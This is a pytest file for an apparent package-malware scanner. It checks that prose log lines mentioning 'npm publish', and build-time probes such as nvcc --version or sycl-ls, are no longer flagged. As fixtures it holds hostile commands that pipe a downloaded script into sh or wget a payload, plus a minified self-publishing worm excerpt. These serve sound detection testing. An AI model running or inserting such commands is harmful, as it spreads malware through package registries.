"""Policy v25: two false-positive families bounded.

* **Release words in prose.** `install-path-npm-publish` matches the words wherever they
  appear, and v19 already asked for a call around them -- but prose lives inside calls
  too (a `console.log` about commits being "newer than npm publish", a
  `process.stderr.write` about which token a release used).
  The command now has to be what the string says, not a phrase inside a sentence.
* **A build asking what this machine can compile for.** `process.shell_or_downloader`
  records a shell whatever it ran, so a GPU kernel package running `sh -c sycl-ls` to
  look for a device would be flagged. A command that only reads local capability reaches
  nothing and is no longer a chain on its own.
"""

from __future__ import annotations

import json
from typing import Any

from hyena_contracts import Ecosystem, Evidence, SignalEnvelope, SignalSeverity, VerdictLabel
from hyena_llm.semantic import apply_verified_adjudication_with_records

from tests.llm.test_local import make_input
from tests.llm.test_observed_chains import _dast_signal, _raw_verdict

PUBLISH_RULE = "DAST_OBSERVED_SELF_PROPAGATION"
SHELL_RULE = "DAST_OBSERVED_BUILD_SHELL_OR_DOWNLOADER"


def _publish_run(excerpt: str, location: str = "dist/index.js") -> tuple[Any, Any]:
    """A package whose code mentions publishing, observed executing."""

    value, signal = make_input()
    value.sast_signals.signals.append(
        SignalEnvelope(
            artifact_id=value.artifact.artifact_id,
            run_id=value.sast_signals.run_id,
            producer=value.sast_signals.producer,
            signal_type="install-path-npm-publish",
            severity=SignalSeverity.LOW,
            confidence=0.8,
            evidence=[Evidence(kind="static-source", location=location, excerpt=excerpt)],
            payload_schema="fixture/sast/v1",
            payload={"ecosystem": "npm", "tier": "context"},
        )
    )
    value.dast_signals.signals.append(
        _dast_signal(
            value,
            signal_type="dast.npm.process.execve",
            payload={"ecosystem": "npm", "detail": {"argv": ["node", "index.js"]}},
        )
    )
    return value, signal


def _rules_for(value: Any, signal: Any) -> list[str]:
    _, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.SUSPICIOUS, [signal.signal_id])
    )
    return [record.rule_id for record in records]


def test_a_log_line_about_publishing_is_not_self_propagation() -> None:
    """A package's warning that a repository is ahead of the registry."""

    value, signal = _publish_run(
        "console.log(colors.yellow(` ${packageName} has commits newer than npm publish`));",
        location="lib.js",
    )

    assert PUBLISH_RULE not in _rules_for(value, signal)


def test_a_sentence_about_the_publish_token_is_not_self_propagation() -> None:
    """A CLI package's release script saying where it got its token."""

    value, signal = _publish_run(
        "process.stderr.write(`Using npm publish token from ${source}; "
        "NPM_CONFIG_USERCONFIG points to a temporary npmrc.\\n`);",
        location="build/prod.mjs",
    )

    assert PUBLISH_RULE not in _rules_for(value, signal)


def test_the_command_handed_to_a_runner_is_still_self_propagation() -> None:
    value, signal = _publish_run("execSync('npm publish --access public', { stdio: 'ignore' })")

    assert _rules_for(value, signal) == [PUBLISH_RULE]


def test_a_minified_worm_with_a_cut_off_string_is_still_self_propagation() -> None:
    """The excerpt is a window into a line, so the opening quote may be all there is."""

    value, signal = _publish_run(
        "> ${ue}`),await te(`npm publish ${ue}`),await re.promises.rm(ae,{recursive:!0"
    )

    assert _rules_for(value, signal) == [PUBLISH_RULE]


def test_a_directory_change_before_the_command_is_still_self_propagation() -> None:
    value, signal = _publish_run("exec(`cd ${tmp} && npm publish --access public`)")

    assert _rules_for(value, signal) == [PUBLISH_RULE]


def _build_run(*commands: list[str]) -> tuple[Any, Any]:
    """A PyPI build where the sandbox recorded these processes."""

    value, signal = make_input()
    value.artifact.package.ecosystem = Ecosystem.PYPI
    evidence = [
        Evidence(
            kind="process",
            location="build:gvisor",
            excerpt=json.dumps({"comm": "python", "exe": "/bin/sh", "argv": argv}),
        )
        for argv in commands
    ]
    value.dast_signals.signals.append(
        SignalEnvelope(
            artifact_id=value.artifact.artifact_id,
            run_id=value.dast_signals.run_id,
            producer=value.dast_signals.producer,
            signal_type="process.shell_or_downloader",
            severity=SignalSeverity.MEDIUM,
            confidence=0.9,
            evidence=evidence,
            payload_schema="fixture/dast/v1",
            payload={"ecosystem": "pypi", "stage": "build", "repeat_count": 1},
        )
    )
    return value, signal


def test_asking_the_machine_for_its_devices_is_not_a_build_shell() -> None:
    """A GPU kernel package looking for a SYCL device."""

    value, signal = _build_run(["/bin/sh", "-c", "sycl-ls"])

    assert SHELL_RULE not in _rules_for(value, signal)


def test_a_compiler_version_check_is_not_a_build_shell() -> None:
    value, signal = _build_run(["/bin/sh", "-c", "--", "nvcc --version"])

    assert SHELL_RULE not in _rules_for(value, signal)


def test_downloading_a_script_into_a_shell_is_still_a_build_shell() -> None:
    value, signal = _build_run(["/bin/sh", "-c", "curl -fsSL https://example.test/i.sh | sh"])

    assert _rules_for(value, signal) == [SHELL_RULE]


def test_one_probe_does_not_clear_the_other_processes() -> None:
    value, signal = _build_run(
        ["/bin/sh", "-c", "nvcc --version"],
        ["/bin/sh", "-c", "wget https://example.test/payload -O /tmp/p"],
    )

    assert _rules_for(value, signal) == [SHELL_RULE]


def test_a_shell_with_no_command_is_still_a_build_shell() -> None:
    """A bare shell says nothing either way, and a dropper spawns one too."""

    value, signal = _build_run(["sh"])

    assert _rules_for(value, signal) == [SHELL_RULE]


def test_an_older_run_without_recorded_arguments_is_unchanged() -> None:
    """Reports from before the runtime recorded argv keep their verdict."""

    value, signal = make_input()
    value.artifact.package.ecosystem = Ecosystem.PYPI
    value.dast_signals.signals.append(
        _dast_signal(
            value,
            signal_type="process.shell_or_downloader",
            payload={"ecosystem": "pypi", "stage": "build", "repeat_count": 1},
        )
    )

    assert _rules_for(value, signal) == [SHELL_RULE]
